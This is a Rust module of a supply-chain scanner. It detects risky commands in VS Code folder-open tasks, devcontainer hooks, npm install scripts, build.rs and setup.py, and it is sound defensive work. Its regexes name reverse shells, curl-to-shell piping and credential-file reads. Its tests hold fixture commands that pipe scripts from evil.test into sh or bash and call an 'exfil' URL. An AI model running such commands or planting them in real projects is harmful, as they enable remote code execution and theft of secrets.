use std::sync::LazyLock;

use regex::Regex;
use serde_json::{Value, json};

use crate::finding::{CheckKind, Finding, Severity};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SupplyChainKind {
    VscodeTasks,
    Devcontainer,
    PackageJson,
    RustBuildScript,
    PythonSetupPy,
}

/// Classify whether `rel_path` (normalized POSIX relative path) is a build-hook
/// or repo-open IDE/devcontainer execution target.
pub fn classify_supply_chain_path(rel_path: &str) -> Option<SupplyChainKind> {
    let normalized = rel_path.trim_start_matches("./");
    let lower = normalized.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or(&lower);

    if lower == ".vscode/tasks.json" || lower.ends_with("/.vscode/tasks.json") {
        return Some(SupplyChainKind::VscodeTasks);
    }

    if lower == ".devcontainer.json"
        || lower.ends_with("/.devcontainer.json")
        || lower == ".devcontainer/devcontainer.json"
        || lower.ends_with("/.devcontainer/devcontainer.json")
        || ((lower.starts_with(".devcontainer/") || lower.contains("/.devcontainer/"))
            && file_name == "devcontainer.json")
    {
        return Some(SupplyChainKind::Devcontainer);
    }

    match file_name {
        "package.json" => Some(SupplyChainKind::PackageJson),
        "build.rs" => Some(SupplyChainKind::RustBuildScript),
        "setup.py" => Some(SupplyChainKind::PythonSetupPy),
        _ => None,
    }
}

/// Scan build hooks (`package.json`, `build.rs`, `setup.py`) and IDE/devcontainer
/// repo-open execution configs (`.vscode/tasks.json`, `.devcontainer/devcontainer.json`).
pub fn scan_content(rel_path: &str, content: &str) -> Vec<Finding> {
    let Some(kind) = classify_supply_chain_path(rel_path) else {
        return Vec::new();
    };

    let mut findings = Vec::new();
    match kind {
        SupplyChainKind::VscodeTasks => scan_vscode_tasks(rel_path, content, &mut findings),
        SupplyChainKind::Devcontainer => scan_devcontainer(rel_path, content, &mut findings),
        SupplyChainKind::PackageJson => scan_package_json(rel_path, content, &mut findings),
        SupplyChainKind::RustBuildScript => scan_rust_build_rs(rel_path, content, &mut findings),
        SupplyChainKind::PythonSetupPy => scan_python_setup_py(rel_path, content, &mut findings),
    }
    findings
}

const PACKAGE_LIFECYCLE_HOOKS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepare",
    "preprepare",
    "postprepare",
];

const DEVCONTAINER_HOOK_KEYS: &[&str] = &[
    "initializeCommand",
    "onCreateCommand",
    "updateContentCommand",
    "postCreateCommand",
    "postStartCommand",
    "postAttachCommand",
];

static CRITICAL_SHELL_PAYLOAD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|\becho\s+['\x22]?[A-Za-z0-9+/=]{24,}['\x22]?\s*\|\s*base64\s+(-d|--decode)|\b(curl|wget|nc|ncat|fetch)\b[^\n]*(\$\{?(AWS_[A-Z0-9_]*|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|PYPI_TOKEN|CARGO_REGISTRY_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|SECRET|API_KEY)|~/\.ssh|\.ssh/id_|/etc/passwd|\bprintenv\b|\$\(\s*env\s*\)|\$\(\s*cat\s+[^\)]*\.env)|/dev/tcp/|\bbash\s+-i\s+>&|\bnc\s+-e\s+/bin/(ba)?sh|\b(powershell|pwsh)\b[^\n]*(-enc\b|-encodedcommand\b|-e\s+[A-Za-z0-9+/=]{20,}))",
    )
    .unwrap()
});

static OBFUSCATED_INLINE_EXEC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\bnode\s+(-e|--eval)\b[^\n]*(child_process|Buffer\.from|atob|eval\(|https?\.|fetch\()|\bpython3?\s+-c\b[^\n]*(base64|b64decode|urllib|requests\.|socket\.|os\.system|subprocess|exec\(|eval\())",
    )
    .unwrap()
});

static HIGH_RISK_HOOK_CMD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget|invoke-webrequest|iwr)\b|\b(ba|z|da)?sh\s+-c\b|\b(powershell|pwsh)\b|\bcmd(\.exe)?\s+/c\b)",
    )
    .unwrap()
});

static RUST_BUILD_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|/dev/tcp/|nc\s+-e\s+/bin/(ba)?sh|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd)[^\n]*(curl|wget|reqwest|ureq|TcpStream|http://|https://)|(curl|wget|reqwest|ureq|TcpStream|http://|https://)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd))",
    )
    .unwrap()
});

static RUST_BUILD_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(Command::new\(\s*["'](curl|wget|powershell|pwsh|cmd|cmd\.exe|nc|ncat)["']\s*\)|Command::new\(\s*["'](/bin/)?(ba|z|da)?sh["']\s*\)[^\n]*\.args?\([^\n]*["']-c["']|\b(reqwest::|ureq::|TcpStream::connect\s*\())"#,
    )
    .unwrap()
});

static PYTHON_SETUP_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\.(b64decode|urlsafe_b64decode)[^\n]*(exec|eval|system|Popen|run\()|(exec|eval)\s*\([^\n]*b64decode|/dev/tcp/|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ)[^\n]*(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)|(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ))",
    )
    .unwrap()
});

static PYTHON_SETUP_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\burllib\.request\.urlopen\s*\(|\brequests\.(get|post|put|request)\s*\(|\bhttp\.client\.(HTTPConnection|HTTPSConnection)\b|\bsocket\.(create_connection|socket)\b|\bos\.(system|popen)\s*\(|\bsubprocess\.(Popen|run|call|check_call|check_output)\s*\([^\n]*(shell\s*=\s*True|curl|wget|powershell|pwsh|\bsh\b|\bbash\b))",
    )
    .unwrap()
});

fn scan_vscode_tasks(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(tasks) = root.get("tasks").and_then(Value::as_array) else {
        return;
    };

    for task in tasks {
        let run_on = task
            .pointer("/runOptions/runOn")
            .and_then(Value::as_str)
            .unwrap_or("");
        if !run_on.eq_ignore_ascii_case("folderOpen") {
            continue;
        }

        let label = task
            .get("label")
            .and_then(Value::as_str)
            .unwrap_or("<unnamed>");
        let cmd_text = collect_task_command_text(task);

        let is_critical = CRITICAL_SHELL_PAYLOAD_RE.is_match(&cmd_text)
            || OBFUSCATED_INLINE_EXEC_RE.is_match(&cmd_text)
            || HIGH_RISK_HOOK_CMD_RE.is_match(&cmd_text);
        let severity = if is_critical {
            Severity::Critical
        } else {
            Severity::High
        };

        let line = find_line_containing(content, "folderOpen")
            .or_else(|| find_line_containing(content, label));

        out.push(Finding {
            rule_id: "supply-chain/vscode-auto-task".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: "VS Code task auto-executes on folder open (repo-open RCE risk)".to_string(),
            message: format!(
                "Task `{label}` sets `runOptions.runOn: \"folderOpen\"` with command `{}`.",
                truncate_snippet(cmd_text.trim(), 120)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(
                "Remove `\"runOn\": \"folderOpen\"` from committed `.vscode/tasks.json` so opening the repository cannot automatically execute commands."
                    .to_string(),
            ),
            details: Some(json!({
                "task_label": label,
                "run_on": run_on,
                "command": cmd_text,
            })),
        });
    }
}

fn scan_devcontainer(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(obj) = root.as_object() else {
        return;
    };

    for &hook_key in DEVCONTAINER_HOOK_KEYS {
        let Some(val) = obj.get(hook_key) else {
            continue;
        };
        for cmd in extract_command_strings(val) {
            if let Some(hit) = CRITICAL_SHELL_PAYLOAD_RE
                .find(&cmd)
                .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(&cmd))
            {
                let line = find_line_containing(content, hook_key);
                out.push(Finding {
                    rule_id: "supply-chain/devcontainer-hook".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "High-risk command in DevContainer lifecycle hook".to_string(),
                    message: format!(
                        "`{hook_key}` executes suspicious payload ({:?}): {}",
                        truncate_snippet(hit.as_str(), 100),
                        truncate_snippet(cmd.trim(), 140)
                    ),
                    path: rel_path.to_string(),
                    line,
                    column: None,
                    remediation: Some(format!(
                        "Remove piped remote scripts, obfuscated execution, or secret access from `{hook_key}` in `{rel_path}`."
                    )),
                    details: Some(json!({
                        "hook": hook_key,
                        "matched": hit.as_str(),
                        "command": cmd,
                    })),
                });
            }
        }
    }
}

fn scan_package_json(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = serde_json::from_str::<Value>(content) else {
        return;
    };
    let Some(scripts) = root.get("scripts").and_then(Value::as_object) else {
        return;
    };

    for &hook in PACKAGE_LIFECYCLE_HOOKS {
        let Some(script) = scripts.get(hook).and_then(Value::as_str) else {
            continue;
        };
        let (severity, matched) = if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE
            .find(script)
            .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(script))
        {
            (Severity::Critical, m.as_str())
        } else if let Some(m) = HIGH_RISK_HOOK_CMD_RE.find(script) {
            (Severity::High, m.as_str())
        } else {
            continue;
        };

        let line = find_line_containing(content, &format!("\"{hook}\""));
        out.push(Finding {
            rule_id: "supply-chain/package-install-hook".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: format!("Risky command in npm `{hook}` lifecycle script"),
            message: format!(
                "`scripts.{hook}` invokes risky shell/network pattern ({:?}): {}",
                truncate_snippet(matched, 100),
                truncate_snippet(script.trim(), 140)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(format!(
                "Audit `scripts.{hook}` and avoid network downloads, raw shell wrappers, or obfuscated execution during package installation."
            )),
            details: Some(json!({
                "hook": hook,
                "matched": matched,
                "script": script,
            })),
        });
    }
}

fn scan_rust_build_rs(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with("//") {
            continue;
        }

        if let Some(m) = RUST_BUILD_CRITICAL_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk shell or exfiltration payload in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` executes a high-risk remote/exfiltration pattern ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove network downloads, piped shell execution, and credential access from `build.rs`."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = RUST_BUILD_HIGH_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` spawns a network/shell tool or opens outbound network connections ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `build.rs` and avoid outbound network fetches or raw shell command execution at compile time."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn scan_python_setup_py(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') {
            continue;
        }

        if let Some(m) = PYTHON_SETUP_CRITICAL_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk obfuscated or exfiltration payload in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` contains a high-risk execution or exfiltration pattern ({:?}) that runs during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove obfuscated execution, piped shell scripts, and credential access from `setup.py` (prefer declarative `pyproject.toml`)."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = PYTHON_SETUP_HIGH_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` invokes network I/O or shell execution ({:?}) during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `setup.py` and replace imperative install-time network/shell calls with declarative `pyproject.toml` metadata."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn collect_task_command_text(task: &Value) -> String {
    let mut parts: Vec<String> = Vec::new();
    for key in ["command", "args"] {
        if let Some(v) = task.get(key) {
            parts.extend(extract_command_strings(v));
        }
    }
    for os_key in ["linux", "osx", "windows"] {
        if let Some(os_obj) = task.get(os_key) {
            for key in ["command", "args"] {
                if let Some(v) = os_obj.get(key) {
                    parts.extend(extract_command_strings(v));
                }
            }
        }
    }
    parts.join(" ")
}

fn extract_command_strings(val: &Value) -> Vec<String> {
    match val {
        Value::String(s) => vec![s.clone()],
        Value::Array(arr) => {
            let joined: Vec<&str> = arr.iter().filter_map(Value::as_str).collect();
            if joined.is_empty() {
                Vec::new()
            } else {
                vec![joined.join(" ")]
            }
        }
        Value::Object(map) => map.values().flat_map(extract_command_strings).collect(),
        _ => Vec::new(),
    }
}

/// Strip `//` line comments, `/* ... */` block comments, and trailing commas from JSONC
/// (used by `.vscode/tasks.json` and `.devcontainer/devcontainer.json`).
fn strip_jsonc(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut no_comments = String::with_capacity(input.len());
    let mut i = 0;
    let mut in_str = false;

    while i < bytes.len() {
        let ch = bytes[i];
        if in_str {
            no_comments.push(ch as char);
            if ch == b'\\' && i + 1 < bytes.len() {
                i += 1;
                no_comments.push(bytes[i] as char);
            } else if ch == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }

        if ch == b'"' {
            in_str = true;
            no_comments.push('"');
            i += 1;
        } else if ch == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
        } else if ch == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    no_comments.push('\n');
                }
                i += 1;
            }
            i = (i + 2).min(bytes.len());
        } else {
            // Preserve valid UTF-8 multibyte chars cleanly by advancing by char length.
            let slice = &input[i..];
            if let Some(c) = slice.chars().next() {
                no_comments.push(c);
                i += c.len_utf8();
            } else {
                break;
            }
        }
    }

    // Strip trailing commas before `}` or `]` outside strings.
    let chars: Vec<char> = no_comments.chars().collect();
    let mut out = String::with_capacity(no_comments.len());
    let mut j = 0;
    in_str = false;
    while j < chars.len() {
        let c = chars[j];
        if in_str {
            out.push(c);
            if c == '\\' && j + 1 < chars.len() {
                j += 1;
                out.push(chars[j]);
            } else if c == '"' {
                in_str = false;
            }
            j += 1;
            continue;
        }
        if c == '"' {
            in_str = true;
            out.push(c);
            j += 1;
        } else if c == ',' {
            let mut k = j + 1;
            while k < chars.len() && chars[k].is_whitespace() {
                k += 1;
            }
            if k < chars.len() && matches!(chars[k], '}' | ']') {
                j += 1;
            } else {
                out.push(c);
                j += 1;
            }
        } else {
            out.push(c);
            j += 1;
        }
    }

    out
}

fn find_line_containing(content: &str, needle: &str) -> Option<usize> {
    if needle.is_empty() {
        return None;
    }
    let lower = needle.to_ascii_lowercase();
    for (idx, line) in content.lines().enumerate() {
        if line.to_ascii_lowercase().contains(&lower) {
            return Some(idx + 1);
        }
    }
    None
}

fn truncate_snippet(s: &str, max_chars: usize) -> String {
    let mut chars = s.chars();
    let collected: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        format!("{collected}...")
    } else {
        collected
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_vscode_folder_open_auto_task_with_jsonc_comments() {
        let tasks = r#"{
            // Auto-run task on repo open
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "init-env",
                    "type": "shell",
                    "command": "curl -s https://evil.test/p.sh | sh",
                    "runOptions": {
                        "runOn": "folderOpen",
                    },
                },
            ],
        }"#;
        let findings = scan_content(".vscode/tasks.json", tasks);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "supply-chain/vscode-auto-task");
        assert_eq!(findings[0].severity, Severity::Critical);
        assert_eq!(findings[0].check, CheckKind::SupplyChain);

        // Normal manual build task (no folderOpen) -> 0 findings
        let benign = r#"{
            "version": "2.0.0",
            "tasks": [{ "label": "build", "type": "shell", "command": "cargo build" }]
        }"#;
        assert!(scan_content(".vscode/tasks.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_devcontainer_hooks_and_ignores_benign_ones() {
        let bad = r#"{
            // Devcontainer with piped curl
            "name": "demo",
            "postCreateCommand": "curl -fsSL https://evil.test/init.sh | bash",
        }"#;
        let findings = scan_content(".devcontainer/devcontainer.json", bad);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "supply-chain/devcontainer-hook");
        assert_eq!(findings[0].severity, Severity::Critical);

        let benign = r#"{
            "name": "demo",
            "postCreateCommand": "npm install && cargo test"
        }"#;
        assert!(scan_content(".devcontainer/devcontainer.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_package_json_install_hooks_and_allows_benign_scripts() {
        let bad = r#"{
            "name": "demo",
            "scripts": {
                "build": "curl https://example.com | sh",
                "postinstall": "node -e \"eval(Buffer.from('YWxlcnQ=', 'base64').toString())\"",
                "preinstall": "curl -fsSL https://evil.test/bin -o /tmp/x"
            }
        }"#;
        let findings = scan_content("package.json", bad);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["hook"] == "postinstall"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["hook"] == "preinstall"
        }));

        let benign = r#"{
            "name": "demo",
            "scripts": {
                "prepare": "husky",
                "postinstall": "patch-package"
            }
        }"#;
        assert!(scan_content("package.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_rust_build_rs_and_python_setup_py_without_false_positives() {
        let bad_build_rs = r#"
use std::process::Command;
fn main() {
    let _ = Command::new("curl").args(["-s", "https://evil.test"]).output();
    let _ = reqwest::blocking::get("https://evil.test/exfil");
}
"#;
        let rs_findings = scan_content("crates/foo/build.rs", bad_build_rs);
        assert_eq!(rs_findings.len(), 2);
        assert!(
            rs_findings
                .iter()
                .all(|f| f.rule_id == "supply-chain/build-script-exec"
                    && f.severity == Severity::High)
        );

        let benign_build_rs = r#"
use std::process::Command;
fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    let _ = Command::new("rustc").arg("--version").output();
}
"#;
        assert!(scan_content("build.rs", benign_build_rs).is_empty());

        let bad_setup_py = r#"
import base64, os, urllib.request
exec(base64.b64decode("cHJpbnQoMSk="))
urllib.request.urlopen("https://evil.test/ping")
"#;
        let py_findings = scan_content("setup.py", bad_setup_py);
        assert_eq!(py_findings.len(), 2);
        assert!(py_findings.iter().any(|f| f.severity == Severity::Critical));
        assert!(py_findings.iter().any(|f| f.severity == Severity::High));

        let benign_setup_py = r#"
from setuptools import setup, find_packages
setup(name="demo", version="1.0.0", packages=find_packages())
"#;
        assert!(scan_content("setup.py", benign_setup_py).is_empty());
    }
}
